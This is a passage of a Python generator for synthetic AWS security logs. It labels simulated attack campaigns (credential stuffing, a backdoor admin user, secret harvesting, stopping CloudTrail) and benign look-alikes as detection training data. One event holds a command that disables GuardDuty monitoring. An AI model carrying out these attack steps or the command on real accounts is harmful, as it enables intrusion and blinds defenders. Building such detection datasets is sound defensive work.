"""Stateful multi-step MITRE ATT&CK attack campaigns and benign confounder scenarios."""

from __future__ import annotations

from datetime import UTC, datetime, timedelta

from .config_loader import CompanyConfig
from .models import EmittedEvent, GroundTruthLabel, ScenarioRecord
from .telemetry import iso_utc, make_auth_endpoint_event, make_cloudtrail_event, make_vpc_flow_event
from .world_state import WorldState


def _ist_to_utc(
    base_date: datetime, day_offset: int, hour_ist: float, tz_offset_min: int
) -> datetime:
    ist_dt = base_date + timedelta(days=day_offset, hours=hour_ist)
    return (ist_dt - timedelta(minutes=tz_offset_min)).replace(tzinfo=UTC)


def _gt(
    anomaly_type: str,
    mitre: str,
    scenario_id: str,
    stage: str,
    severity: str,
    is_anomaly: int = 1,
    is_hard_negative: int = 0,
) -> GroundTruthLabel:
    return GroundTruthLabel(
        event_id="",
        is_anomaly=is_anomaly,
        is_hard_negative=is_hard_negative,
        anomaly_type=anomaly_type,
        mitre_technique=mitre,
        scenario_id=scenario_id,
        attack_stage=stage,
        severity_hint=severity,
    )


def _day_slot(days: int, frac: float, minimum: int = 0) -> int:
    idx = int(round((days - 1) * frac))
    return max(minimum, min(days - 1, idx))


def _record_event(
    bucket: list[EmittedEvent],
    record: ScenarioRecord,
    evt: EmittedEvent | None,
    suppressed_desc: str = "",
) -> None:
    if evt is None:
        if suppressed_desc:
            record.suppressed_during_trail_gap.append(suppressed_desc)
        return
    bucket.append(evt)
    record.event_ids.append(evt.unified["event_id"])


def get_cloudtrail_gap_window(config: CompanyConfig, days: int) -> tuple[datetime, datetime]:
    base_date = datetime.strptime(config.simulation_start_date, "%Y-%m-%d")
    d3 = _day_slot(days, 0.62, minimum=min(2, days - 1))
    gap_start = _ist_to_utc(base_date, d3, 2.55, config.timezone_offset_minutes)
    return gap_start, gap_start + timedelta(minutes=28)


def inject_all_scenarios(
    state: WorldState,
    config: CompanyConfig,
    days: int,
) -> tuple[list[EmittedEvent], list[ScenarioRecord]]:
    """Inject 10 MITRE ATT&CK attack campaigns and 6 benign confounders across the window."""
    base_date = datetime.strptime(config.simulation_start_date, "%Y-%m-%d")
    tz = config.timezone_offset_minutes
    acct = config.aws_account_id
    region = config.primary_region
    events: list[EmittedEvent] = []
    manifests: list[ScenarioRecord] = []

    gap_start, gap_end = get_cloudtrail_gap_window(config, days)
    if not any(s == gap_start and e == gap_end for s, e, _ in state.cloudtrail_gap_windows):
        state.cloudtrail_gap_windows.append((gap_start, gap_end, "SCEN-003"))

    # Benign Confounder BEN-001: Late-night on-call DevOps VPN fix
    b1_day = _day_slot(days, 0.15)
    b1_emp = state.pick_employee_by_role("DevOps", 0)
    b1_ts = _ist_to_utc(base_date, b1_day, 2.25, tz)
    b1_geo = config.vpn_gateways[0]
    b1_corr = state.next_correlation_id("ben")
    b1_sess = state.open_session(
        b1_emp,
        b1_geo,
        b1_emp.primary_user_agent,
        b1_ts,
        "AssumedRole",
        "NovaFinDevOpsAdminRole",
        True,
    )
    b1_rec = ScenarioRecord(
        scenario_id="BEN-001",
        title="Late-night on-call SRE incident remediation",
        kind="benign_confounder",
        mitre_techniques=[],
        target_users=[b1_emp.user_id],
        start_time=iso_utc(b1_ts),
        end_time=iso_utc(b1_ts + timedelta(minutes=22)),
        severity="Low",
        description="Legitimate DevOps engineer connects over corporate WireGuard VPN at 02:15 IST to inspect logs and restart an EC2 API node.",
    )
    b1_lbl = _gt(
        "normal_hard_negative",
        "",
        "BEN-001",
        "oncall_remediation",
        "Low",
        is_anomaly=0,
        is_hard_negative=1,
    )
    _record_event(
        events,
        b1_rec,
        make_auth_endpoint_event(
            state,
            b1_ts,
            b1_emp,
            b1_geo,
            "VPNConnect",
            "auth",
            auth_method="wireguard_cert",
            mfa_used=True,
            session_id=b1_sess.session_id,
            correlation_id=b1_corr,
            label=b1_lbl,
        ),
    )
    for i, (svc, name, ro) in enumerate(
        [
            ("ec2", "DescribeInstances", True),
            ("logs", "FilterLogEvents", True),
            ("ec2", "RebootInstances", False),
            ("cloudwatch", "PutMetricData", False),
        ]
    ):
        _record_event(
            events,
            b1_rec,
            make_cloudtrail_event(
                state,
                b1_ts + timedelta(minutes=2 + i * 3),
                b1_sess,
                svc,
                name,
                ro,
                resource_arn=f"arn:aws:ec2:{region}:{acct}:instance/i-0a1b2c3d4e5f00101",
                resource_type="AWS::EC2::Instance",
                resource_name="i-0a1b2c3d4e5f00101",
                correlation_id=b1_corr,
                label=b1_lbl,
            ),
        )
    manifests.append(b1_rec)

    # Benign Confounder BEN-002: Authorized multi-region security audit
    b2_day = _day_slot(days, 0.30)
    b2_svc = state.pick_service("security-audit-role")
    b2_ts = _ist_to_utc(base_date, b2_day, 11.5, tz)
    b2_corr = state.next_correlation_id("ben")
    b2_sess = state.open_session(
        b2_svc,
        b2_svc.home_geo,
        b2_svc.primary_user_agent,
        b2_ts,
        "AssumedRole",
        "security-audit-role",
        False,
    )
    b2_rec = ScenarioRecord(
        scenario_id="BEN-002",
        title="Authorized quarterly cloud security audit scan",
        kind="benign_confounder",
        mitre_techniques=[],
        target_users=[b2_svc.user_id],
        start_time=iso_utc(b2_ts),
        end_time=iso_utc(b2_ts + timedelta(minutes=16)),
        severity="Low",
        description="Scheduled ScoutSuite audit enumerates IAM policies, S3 buckets, and EC2 security groups across primary and DR regions.",
    )
    b2_lbl = _gt(
        "normal_hard_negative",
        "",
        "BEN-002",
        "authorized_audit",
        "Low",
        is_anomaly=0,
        is_hard_negative=1,
    )
    for i, (svc, name, reg) in enumerate(
        [
            ("iam", "ListUsers", region),
            ("iam", "ListRoles", region),
            ("iam", "ListAttachedRolePolicies", region),
            ("s3", "ListBuckets", region),
            ("ec2", "DescribeSecurityGroups", region),
            ("ec2", "DescribeInstances", config.secondary_region),
            ("kms", "ListKeys", region),
            ("cloudtrail", "DescribeTrails", region),
        ]
    ):
        _record_event(
            events,
            b2_rec,
            make_cloudtrail_event(
                state,
                b2_ts + timedelta(seconds=i * 95),
                b2_sess,
                svc,
                name,
                True,
                region=reg,
                resource_name=name,
                correlation_id=b2_corr,
                label=b2_lbl,
            ),
        )
    manifests.append(b2_rec)

    # Benign Confounder BEN-003: Nightly high-volume ETL spike
    b3_day = _day_slot(days, 0.44)
    b3_svc = state.pick_service("etl-nightly-role")
    b3_ts = _ist_to_utc(base_date, b3_day, 2.0, tz)
    b3_corr = state.next_correlation_id("ben")
    b3_sess = state.open_session(
        b3_svc,
        b3_svc.home_geo,
        b3_svc.primary_user_agent,
        b3_ts,
        "AssumedRole",
        "etl-nightly-role",
        False,
    )
    b3_rec = ScenarioRecord(
        scenario_id="BEN-003",
        title="High-volume nightly analytics ETL sync",
        kind="benign_confounder",
        mitre_techniques=[],
        target_users=[b3_svc.user_id],
        start_time=iso_utc(b3_ts),
        end_time=iso_utc(b3_ts + timedelta(minutes=18)),
        severity="Low",
        description="Routine high-throughput S3 data pipeline transfers ~350 MB internally from warehouse buckets at 02:00 IST.",
    )
    b3_lbl = _gt(
        "normal_hard_negative",
        "",
        "BEN-003",
        "scheduled_etl",
        "Low",
        is_anomaly=0,
        is_hard_negative=1,
    )
    for i in range(10):
        t = b3_ts + timedelta(seconds=i * 80)
        _record_event(
            events,
            b3_rec,
            make_cloudtrail_event(
                state,
                t,
                b3_sess,
                "s3",
                "GetObject",
                True,
                resource_arn="arn:aws:s3:::novafin-analytics-warehouse/monthly/shard.parquet",
                resource_type="AWS::S3::Object",
                resource_name="novafin-analytics-warehouse",
                resource_sensitivity="confidential",
                bytes_out=32_000_000,
                correlation_id=b3_corr,
                label=b3_lbl,
            ),
        )
    _record_event(
        events,
        b3_rec,
        make_vpc_flow_event(
            state,
            b3_ts + timedelta(minutes=5),
            b3_svc,
            b3_svc.home_geo,
            config.aws_service_ips["s3"],
            443,
            bytes_in=450_000,
            bytes_out=320_000_000,
            packets=225_000,
            duration_ms=140_000,
            interface_id=config.internal_subnets["etl"]["eni"],
            session_id=b3_sess.session_id,
            correlation_id=b3_corr,
            label=b3_lbl,
        ),
    )
    manifests.append(b3_rec)

    # Benign Confounder BEN-004: New intern onboarding mistakes
    b4_day = _day_slot(days, 0.56)
    b4_emp = state.pick_employee_by_role("Intern", 1)
    b4_ts = _ist_to_utc(base_date, b4_day, 10.6, tz)
    b4_geo = config.office_endpoints[b4_emp.office_key][0]
    b4_corr = state.next_correlation_id("ben")
    b4_sess = state.open_session(
        b4_emp,
        b4_geo,
        b4_emp.primary_user_agent,
        b4_ts,
        "AssumedRole",
        "NovaFinInternReadOnlyRole",
        True,
    )
    b4_rec = ScenarioRecord(
        scenario_id="BEN-004",
        title="Intern onboarding login typos and AccessDenied calls",
        kind="benign_confounder",
        mitre_techniques=[],
        target_users=[b4_emp.user_id],
        start_time=iso_utc(b4_ts),
        end_time=iso_utc(b4_ts + timedelta(minutes=12)),
        severity="Low",
        description="New intern mistypes SSO password twice from office Wi-Fi, succeeds with MFA, then accidentally tries listing a restricted HR bucket.",
    )
    b4_lbl = _gt(
        "normal_hard_negative",
        "",
        "BEN-004",
        "onboarding_mistake",
        "Low",
        is_anomaly=0,
        is_hard_negative=1,
    )
    for i in range(2):
        _record_event(
            events,
            b4_rec,
            make_auth_endpoint_event(
                state,
                b4_ts + timedelta(seconds=i * 30),
                b4_emp,
                b4_geo,
                "SSOLogin",
                "auth",
                status="failure",
                mfa_used=False,
                error_code="INVALID_PASSWORD",
                error_message="Password verification failed",
                session_id=b4_sess.session_id,
                correlation_id=b4_corr,
                label=b4_lbl,
            ),
        )
    _record_event(
        events,
        b4_rec,
        make_auth_endpoint_event(
            state,
            b4_ts + timedelta(seconds=75),
            b4_emp,
            b4_geo,
            "SSOLogin",
            "auth",
            status="success",
            mfa_used=True,
            session_id=b4_sess.session_id,
            correlation_id=b4_corr,
            label=b4_lbl,
        ),
    )
    for i in range(3):
        _record_event(
            events,
            b4_rec,
            make_cloudtrail_event(
                state,
                b4_ts + timedelta(minutes=3 + i * 2),
                b4_sess,
                "s3",
                "GetObject",
                True,
                resource_arn="arn:aws:s3:::novafin-hr-records/handbook.pdf",
                resource_type="AWS::S3::Object",
                resource_name="novafin-hr-records",
                resource_sensitivity="restricted",
                status="failure",
                error_code="AccessDenied",
                error_message="Not authorized to perform s3:GetObject",
                correlation_id=b4_corr,
                label=b4_lbl,
            ),
        )
    manifests.append(b4_rec)

    # Benign Confounder BEN-005: Approved Terraform IAM/SG change window
    b5_day = _day_slot(days, 0.72)
    b5_emp = state.pick_employee_by_role("DevOps", 2)
    b5_ts = _ist_to_utc(base_date, b5_day, 15.0, tz)
    b5_geo = config.office_endpoints[b5_emp.office_key][0]
    b5_corr = state.next_correlation_id("ben")
    tf_ua = "Terraform/1.9.6 (+https://www.terraform.io) aws-sdk-go-v2/1.32.0"
    b5_sess = state.open_session(
        b5_emp, b5_geo, tf_ua, b5_ts, "AssumedRole", "NovaFinDevOpsAdminRole", True
    )
    b5_rec = ScenarioRecord(
        scenario_id="BEN-005",
        title="Scheduled Terraform IAM and Security Group maintenance",
        kind="benign_confounder",
        mitre_techniques=[],
        target_users=[b5_emp.user_id],
        start_time=iso_utc(b5_ts),
        end_time=iso_utc(b5_ts + timedelta(minutes=14)),
        severity="Low",
        description="Approved daytime infrastructure change modifies application security group egress and updates a staging IAM policy.",
    )
    b5_lbl = _gt(
        "normal_hard_negative",
        "",
        "BEN-005",
        "approved_iac_change",
        "Low",
        is_anomaly=0,
        is_hard_negative=1,
    )
    for i, (svc, name, rname) in enumerate(
        [
            ("iam", "PutRolePolicy", "NovaFinDevRole"),
            ("ec2", "AuthorizeSecurityGroupEgress", "novafin-app-sg"),
            ("ec2", "DescribeSecurityGroups", "novafin-app-sg"),
            ("s3", "PutObject", "novafin-staging-logs"),
        ]
    ):
        _record_event(
            events,
            b5_rec,
            make_cloudtrail_event(
                state,
                b5_ts + timedelta(minutes=i * 3),
                b5_sess,
                svc,
                name,
                name.startswith("Describe"),
                resource_name=rname,
                request_params={"source": "terraform-apply"},
                correlation_id=b5_corr,
                label=b5_lbl,
            ),
        )
    manifests.append(b5_rec)

    # Benign Confounder BEN-006: Finance month-end closing invoice burst
    b6_day = _day_slot(days, 0.87)
    b6_emp = state.pick_employee_by_role("Finance", 1)
    b6_ts = _ist_to_utc(base_date, b6_day, 16.0, tz)
    b6_geo = config.office_endpoints[b6_emp.office_key][0]
    b6_corr = state.next_correlation_id("ben")
    b6_sess = state.open_session(
        b6_emp, b6_geo, b6_emp.primary_user_agent, b6_ts, "AssumedRole", "NovaFinFinanceRole", True
    )
    b6_rec = ScenarioRecord(
        scenario_id="BEN-006",
        title="Finance month-end invoice reconciliation burst",
        kind="benign_confounder",
        mitre_techniques=[],
        target_users=[b6_emp.user_id],
        start_time=iso_utc(b6_ts),
        end_time=iso_utc(b6_ts + timedelta(minutes=25)),
        severity="Low",
        description="Legitimate daytime read surge by Finance user on novafin-finance-invoices from corporate office during close week.",
    )
    b6_lbl = _gt(
        "normal_hard_negative",
        "",
        "BEN-006",
        "business_spike",
        "Low",
        is_anomaly=0,
        is_hard_negative=1,
    )
    for i in range(18):
        _record_event(
            events,
            b6_rec,
            make_cloudtrail_event(
                state,
                b6_ts + timedelta(seconds=i * 75),
                b6_sess,
                "s3",
                "GetObject",
                True,
                resource_arn=f"arn:aws:s3:::novafin-finance-invoices/close/inv-{i:03d}.pdf",
                resource_type="AWS::S3::Object",
                resource_name="novafin-finance-invoices",
                resource_sensitivity="confidential",
                bytes_out=state.rng.randint(250_000, 1_400_000),
                correlation_id=b6_corr,
                label=b6_lbl,
            ),
        )
    manifests.append(b6_rec)

    # SCEN-001: Credential Stuffing & Impossible Travel Takeover (T1110.004, T1078.004)
    s1_day = _day_slot(days, 0.22, minimum=min(1, days - 1))
    s1_victim = state.pick_employee_by_role("Finance", 0)
    s1_office_ts = _ist_to_utc(base_date, s1_day, 14.0, tz)
    s1_attack_ts = s1_office_ts + timedelta(minutes=4)
    s1_corr = state.next_correlation_id("atk")
    s1_office_geo = config.office_endpoints[s1_victim.office_key][0]
    s1_attacker_geo = config.threat_endpoints["eastern_eu_vps"]
    s1_rec = ScenarioRecord(
        scenario_id="SCEN-001",
        title="Credential stuffing and impossible travel takeover",
        kind="attack",
        mitre_techniques=["T1110.004", "T1078.004", "T1530"],
        target_users=[s1_victim.user_id],
        start_time=iso_utc(s1_office_ts),
        end_time=iso_utc(s1_attack_ts + timedelta(minutes=16)),
        severity="High",
        description="Distributed password spray against multiple employees followed by successful login to a Finance account from Bucharest 4 minutes after a Mumbai office login, then sensitive invoice and payroll access.",
    )
    # Normal prior office touchpoint establishing impossible travel baseline (unlabeled benign anchor)
    s1_anchor_sess = state.open_session(
        s1_victim,
        s1_office_geo,
        s1_victim.primary_user_agent,
        s1_office_ts,
        "AssumedRole",
        "NovaFinFinanceRole",
        True,
    )
    events.append(
        make_auth_endpoint_event(
            state,
            s1_office_ts,
            s1_victim,
            s1_office_geo,
            "SSOLogin",
            "auth",
            status="success",
            mfa_used=True,
            session_id=s1_anchor_sess.session_id,
            correlation_id=s1_corr,
        )
    )
    state.update_geo_history(s1_victim.user_id, s1_office_ts, s1_office_geo)

    # Spray phase across 8 employees
    for i in range(14):
        target = state.employees[i % len(state.employees)]
        spray_geo = config.credential_spray_pool[i % len(config.credential_spray_pool)]
        t = s1_office_ts + timedelta(seconds=30 + i * 11)
        _record_event(
            events,
            s1_rec,
            make_auth_endpoint_event(
                state,
                t,
                target,
                spray_geo,
                "SSOLogin",
                "auth",
                status="failure",
                auth_method="password_only",
                mfa_used=False,
                user_agent="python-requests/2.32.3",
                error_code="INVALID_PASSWORD",
                error_message="Credential stuffing attempt rejected",
                correlation_id=s1_corr,
                label=_gt(
                    "credential_stuffing", "T1110.004", "SCEN-001", "credential_access", "Medium"
                ),
            ),
        )

    s1_sess = state.open_session(
        s1_victim,
        s1_attacker_geo,
        "python-requests/2.32.3",
        s1_attack_ts,
        "IAMUser",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    _record_event(
        events,
        s1_rec,
        make_auth_endpoint_event(
            state,
            s1_attack_ts,
            s1_victim,
            s1_attacker_geo,
            "SSOLogin",
            "auth",
            status="success",
            auth_method="password_only",
            mfa_used=False,
            user_agent="python-requests/2.32.3",
            session_id=s1_sess.session_id,
            correlation_id=s1_corr,
            label=_gt("impossible_travel", "T1078.004", "SCEN-001", "initial_access", "High"),
        ),
    )
    _record_event(
        events,
        s1_rec,
        make_cloudtrail_event(
            state,
            s1_attack_ts + timedelta(seconds=25),
            s1_sess,
            "signin",
            "ConsoleLogin",
            False,
            mfa_used=False,
            correlation_id=s1_corr,
            label=_gt("impossible_travel", "T1078.004", "SCEN-001", "initial_access", "High"),
        ),
    )
    for i, (svc, name, bname, sens, ro) in enumerate(
        [
            ("sts", "GetCallerIdentity", "caller-identity", "internal", True),
            ("s3", "ListBuckets", "all-buckets", "internal", True),
            ("s3", "GetObject", "novafin-prod-payroll", "restricted", True),
            ("s3", "GetObject", "novafin-prod-payroll", "restricted", True),
            ("s3", "GetObject", "novafin-finance-invoices", "confidential", True),
        ]
    ):
        _record_event(
            events,
            s1_rec,
            make_cloudtrail_event(
                state,
                s1_attack_ts + timedelta(minutes=1 + i * 2),
                s1_sess,
                svc,
                name,
                ro,
                resource_arn=f"arn:aws:s3:::{bname}/2026-12/export-{i}.csv"
                if svc == "s3"
                else f"arn:aws:sts::{acct}:caller-identity",
                resource_type="AWS::S3::Object" if svc == "s3" else "AWS::STS::Identity",
                resource_name=bname,
                resource_sensitivity=sens,
                bytes_out=state.rng.randint(850_000, 4_200_000) if name == "GetObject" else 2200,
                correlation_id=s1_corr,
                label=_gt(
                    "account_takeover_collection",
                    "T1530" if name == "GetObject" else "T1580",
                    "SCEN-001",
                    "collection",
                    "High",
                ),
            ),
        )
    manifests.append(s1_rec)

    # SCEN-002: Stolen Access Key Reconnaissance & IAM PrivEsc
    s2_day = _day_slot(days, 0.36, minimum=min(2, days - 1))
    s2_victim = state.pick_employee_by_role("Developer", 2)
    s2_ts = _ist_to_utc(base_date, s2_day, 3.2, tz)
    s2_geo = config.threat_endpoints["tor_exit_node"]
    s2_corr = state.next_correlation_id("atk")
    s2_ua = "Boto3/1.35.12 Botocore/1.35.12 Python/3.10.14 Linux/5.15.0"
    s2_sess = state.open_session(
        s2_victim,
        s2_geo,
        s2_ua,
        s2_ts,
        "IAMUser",
        mfa_authenticated=False,
        access_key_id=s2_victim.access_key_id,
        session_prefix="atk",
    )
    backdoor_key = state.make_access_key("rogue:svc-ops-backup", temporary=False)
    state.rogue_iam_users["svc-ops-backup"] = {
        "created_by": s2_victim.username,
        "access_key_id": backdoor_key,
    }
    state.rogue_access_keys[backdoor_key] = "svc-ops-backup"
    state.attached_admin_principals.add("svc-ops-backup")
    s2_rec = ScenarioRecord(
        scenario_id="SCEN-002",
        title="Leaked IAM access key recon and privilege escalation",
        kind="attack",
        mitre_techniques=["T1552.001", "T1078.004", "T1580", "T1098", "T1098.003"],
        target_users=[s2_victim.user_id],
        start_time=iso_utc(s2_ts),
        end_time=iso_utc(s2_ts + timedelta(minutes=18)),
        severity="High",
        description="Developer static key abused from anonymous proxy exit node to enumerate IAM/S3/EC2, create backdoor user svc-ops-backup, mint a new access key, and attach AdministratorAccess.",
        metadata={"backdoor_user": "svc-ops-backup", "backdoor_key": backdoor_key},
    )
    steps = [
        (
            "sts",
            "GetCallerIdentity",
            True,
            "T1552.001",
            "initial_access",
            "caller-identity",
            "internal",
        ),
        ("iam", "ListUsers", True, "T1580", "discovery", "iam-directory", "confidential"),
        ("iam", "ListRoles", True, "T1580", "discovery", "iam-directory", "confidential"),
        (
            "iam",
            "ListAttachedUserPolicies",
            True,
            "T1580",
            "discovery",
            s2_victim.username,
            "confidential",
        ),
        ("s3", "ListBuckets", True, "T1580", "discovery", "all-buckets", "internal"),
        ("ec2", "DescribeInstances", True, "T1580", "discovery", "ec2-fleet", "internal"),
        ("iam", "CreateUser", False, "T1098", "persistence", "svc-ops-backup", "restricted"),
        ("iam", "CreateAccessKey", False, "T1098", "persistence", "svc-ops-backup", "restricted"),
        (
            "iam",
            "AttachUserPolicy",
            False,
            "T1098.003",
            "privilege_escalation",
            "AdministratorAccess",
            "restricted",
        ),
    ]
    for i, (svc, name, ro, mitre, stage, rname, sens) in enumerate(steps):
        params = (
            {"userName": "svc-ops-backup"} if "User" in name or name == "CreateAccessKey" else {}
        )
        if name == "AttachUserPolicy":
            params = {
                "userName": "svc-ops-backup",
                "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess",
            }
        resp = (
            {"accessKey": {"accessKeyId": backdoor_key, "status": "Active"}}
            if name == "CreateAccessKey"
            else {}
        )
        _record_event(
            events,
            s2_rec,
            make_cloudtrail_event(
                state,
                s2_ts + timedelta(seconds=i * 95),
                s2_sess,
                svc,
                name,
                ro,
                resource_arn=f"arn:aws:iam::{acct}:user/{rname}"
                if svc == "iam"
                else f"arn:aws:{svc}:{region}:{acct}:{rname}",
                resource_type=f"AWS::{svc.upper()}::Resource",
                resource_name=rname,
                resource_sensitivity=sens,
                request_params=params,
                response_elements=resp,
                correlation_id=s2_corr,
                label=_gt("iam_privesc", mitre, "SCEN-002", stage, "High"),
            ),
        )
    manifests.append(s2_rec)

    # SCEN-008: Secrets Manager Harvesting & Cross-Role Lateral Movement
    s8_day = _day_slot(days, 0.50, minimum=min(2, days - 1))
    s8_victim = state.pick_employee_by_role("Developer", 5)
    s8_ts = _ist_to_utc(base_date, s8_day, 23.1, tz)
    s8_geo = config.threat_endpoints["bulletproof_proxy"]
    s8_corr = state.next_correlation_id("atk")
    s8_sess1 = state.open_session(
        s8_victim,
        s8_geo,
        "aws-cli/2.17.42 Linux/6.6.0",
        s8_ts,
        "IAMUser",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    s8_sess2 = state.open_session(
        s8_victim,
        s8_geo,
        "aws-cli/2.17.42 Linux/6.6.0",
        s8_ts + timedelta(minutes=2),
        "AssumedRole",
        "NovaFinProdDeployRole",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    s8_rec = ScenarioRecord(
        scenario_id="SCEN-008",
        title="Cross-role AssumeRole chaining and Secrets Manager dumping",
        kind="attack",
        mitre_techniques=["T1550.001", "T1555.006"],
        target_users=[s8_victim.user_id],
        start_time=iso_utc(s8_ts),
        end_time=iso_utc(s8_ts + timedelta(minutes=14)),
        severity="High",
        description="Compromised developer session assumes NovaFinProdDeployRole from an external relay IP and reads every production payment, ledger, and KYC API secret.",
    )
    _record_event(
        events,
        s8_rec,
        make_cloudtrail_event(
            state,
            s8_ts,
            s8_sess1,
            "sts",
            "AssumeRole",
            False,
            resource_arn=f"arn:aws:iam::{acct}:role/NovaFinProdDeployRole",
            resource_type="AWS::IAM::Role",
            resource_name="NovaFinProdDeployRole",
            resource_sensitivity="restricted",
            request_params={"roleArn": f"arn:aws:iam::{acct}:role/NovaFinProdDeployRole"},
            correlation_id=s8_corr,
            label=_gt("lateral_role_chain", "T1550.001", "SCEN-008", "lateral_movement", "High"),
        ),
    )
    _record_event(
        events,
        s8_rec,
        make_cloudtrail_event(
            state,
            s8_ts + timedelta(minutes=2),
            s8_sess2,
            "secretsmanager",
            "ListSecrets",
            True,
            resource_name="all-secrets",
            resource_sensitivity="restricted",
            correlation_id=s8_corr,
            label=_gt("secret_harvesting", "T1555.006", "SCEN-008", "credential_access", "High"),
        ),
    )
    for i, sec in enumerate(config.secrets):
        _record_event(
            events,
            s8_rec,
            make_cloudtrail_event(
                state,
                s8_ts + timedelta(minutes=4 + i * 2),
                s8_sess2,
                "secretsmanager",
                "GetSecretValue",
                True,
                resource_arn=f"arn:aws:secretsmanager:{region}:{acct}:secret:{sec.name}",
                resource_type="AWS::SecretsManager::Secret",
                resource_name=sec.name,
                resource_sensitivity=sec.sensitivity,
                request_params={"secretId": sec.name},
                correlation_id=s8_corr,
                label=_gt(
                    "secret_harvesting", "T1555.006", "SCEN-008", "credential_access", "High"
                ),
            ),
        )
    _record_event(
        events,
        s8_rec,
        make_cloudtrail_event(
            state,
            s8_ts + timedelta(minutes=12),
            s8_sess2,
            "ssm",
            "GetParametersByPath",
            True,
            resource_name="/prod/payments/",
            resource_sensitivity="restricted",
            request_params={"path": "/prod/payments/", "withDecryption": True},
            correlation_id=s8_corr,
            label=_gt("secret_harvesting", "T1555.006", "SCEN-008", "credential_access", "High"),
        ),
    )
    manifests.append(s8_rec)

    # SCEN-003: Defense Evasion (MFA Removal, StopLogging gap, Disable GuardDuty)
    s3_victim = state.pick_employee_by_role("DevOps", 1)
    s3_geo = config.threat_endpoints["bulletproof_proxy"]
    s3_ts = gap_start - timedelta(minutes=3)
    s3_corr = state.next_correlation_id("atk")
    s3_sess = state.open_session(
        s3_victim,
        s3_geo,
        "aws-cli/2.15.0 Python/3.11.6 Linux/6.1.0",
        s3_ts,
        "AssumedRole",
        "NovaFinDevOpsAdminRole",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    s3_rec = ScenarioRecord(
        scenario_id="SCEN-003",
        title="Defense evasion with CloudTrail logging gap and MFA removal",
        kind="attack",
        mitre_techniques=["T1562.006", "T1562.008", "T1098"],
        target_users=[s3_victim.user_id],
        start_time=iso_utc(s3_ts),
        end_time=iso_utc(gap_end + timedelta(minutes=5)),
        severity="High",
        description="Compromised SRE admin deactivates MFA, suspends CloudTrail logging for 28 minutes (real telemetry gap in CloudTrail stream), disables GuardDuty, and operates covertly visible only in VPC Flow and endpoint logs until logging resumes.",
        metadata={
            "cloudtrail_gap_start": iso_utc(gap_start),
            "cloudtrail_gap_end": iso_utc(gap_end),
        },
    )
    _record_event(
        events,
        s3_rec,
        make_cloudtrail_event(
            state,
            s3_ts,
            s3_sess,
            "iam",
            "DeactivateMFADevice",
            False,
            resource_arn=f"arn:aws:iam::{acct}:user/{s3_victim.username}",
            resource_type="AWS::IAM::User",
            resource_name=s3_victim.username,
            resource_sensitivity="restricted",
            correlation_id=s3_corr,
            label=_gt("defense_evasion", "T1562.006", "SCEN-003", "defense_evasion", "High"),
        ),
    )
    s3_victim.mfa_enabled = False
    _record_event(
        events,
        s3_rec,
        make_cloudtrail_event(
            state,
            gap_start - timedelta(seconds=2),
            s3_sess,
            "cloudtrail",
            "StopLogging",
            False,
            resource_arn=f"arn:aws:cloudtrail:{region}:{acct}:trail/{config.cloudtrail_name}",
            resource_type="AWS::CloudTrail::Trail",
            resource_name=config.cloudtrail_name,
            resource_sensitivity="restricted",
            request_params={"name": config.cloudtrail_name},
            correlation_id=s3_corr,
            respect_trail_gap=False,
            label=_gt("defense_evasion", "T1562.008", "SCEN-003", "defense_evasion", "High"),
        ),
    )
    # During the 28-minute CloudTrail blind spot, CloudTrail calls are realistically dropped
    _record_event(
        events,
        s3_rec,
        make_cloudtrail_event(
            state,
            gap_start + timedelta(minutes=4),
            s3_sess,
            "guardduty",
            "UpdateDetector",
            False,
            resource_name=config.guardduty_detector_id,
            resource_sensitivity="restricted",
            request_params={"detectorId": config.guardduty_detector_id, "enable": False},
            correlation_id=s3_corr,
            label=_gt("defense_evasion", "T1562.006", "SCEN-003", "defense_evasion", "High"),
        ),
        suppressed_desc=f"{iso_utc(gap_start + timedelta(minutes=4))} guardduty:UpdateDetector(enable=false)",
    )
    _record_event(
        events,
        s3_rec,
        make_cloudtrail_event(
            state,
            gap_start + timedelta(minutes=9),
            s3_sess,
            "iam",
            "CreateUser",
            False,
            resource_name="svc-shadow-audit",
            resource_sensitivity="restricted",
            correlation_id=s3_corr,
            label=_gt("iam_privesc", "T1098", "SCEN-003", "persistence", "High"),
        ),
        suppressed_desc=f"{iso_utc(gap_start + timedelta(minutes=9))} iam:CreateUser(svc-shadow-audit)",
    )
    state.rogue_iam_users["svc-shadow-audit"] = {
        "created_by": s3_victim.username,
        "during_trail_gap": True,
    }
    # Endpoint & VPC Flow logs are NOT silenced during the CloudTrail gap!
    _record_event(
        events,
        s3_rec,
        make_auth_endpoint_event(
            state,
            gap_start + timedelta(minutes=11),
            s3_victim,
            s3_geo,
            "ProcessExec",
            "endpoint",
            process_name="aws",
            command_summary="aws guardduty update-detector --no-enable",
            target_path="/root/.aws/config",
            bytes_out=4200,
            session_id=s3_sess.session_id,
            correlation_id=s3_corr,
            label=_gt("defense_evasion", "T1562.006", "SCEN-003", "defense_evasion", "High"),
        ),
    )
    _record_event(
        events,
        s3_rec,
        make_vpc_flow_event(
            state,
            gap_start + timedelta(minutes=15),
            s3_victim,
            s3_geo,
            config.aws_service_ips["iam"],
            443,
            bytes_in=14_000,
            bytes_out=68_000,
            packets=60,
            duration_ms=12_000,
            session_id=s3_sess.session_id,
            correlation_id=s3_corr,
            label=_gt("defense_evasion", "T1562.008", "SCEN-003", "defense_evasion", "High"),
        ),
    )
    # Trail restarted cleanly by automated drift control
    _record_event(
        events,
        s3_rec,
        make_cloudtrail_event(
            state,
            gap_end + timedelta(seconds=5),
            s3_sess,
            "cloudtrail",
            "StartLogging",
            False,
            resource_arn=f"arn:aws:cloudtrail:{region}:{acct}:trail/{config.cloudtrail_name}",
            resource_type="AWS::CloudTrail::Trail",
            resource_name=config.cloudtrail_name,
            resource_sensitivity="restricted",
            request_params={"name": config.cloudtrail_name},
            correlation_id=s3_corr,
            respect_trail_gap=False,
            label=_gt("defense_evasion", "T1562.008", "SCEN-003", "defense_evasion", "High"),
        ),
    )
    manifests.append(s3_rec)

    # SCEN-004: S3 PII/Payroll Exfiltration & Cross-Account RDS Snapshot Share
    s4_day = _day_slot(days, 0.69, minimum=min(3, days - 1))
    s4_victim = state.pick_employee_by_role("DevOps", 3)
    s4_ts = _ist_to_utc(base_date, s4_day, 1.4, tz)
    s4_geo = config.threat_endpoints["exfil_drop_host"]
    s4_corr = state.next_correlation_id("atk")
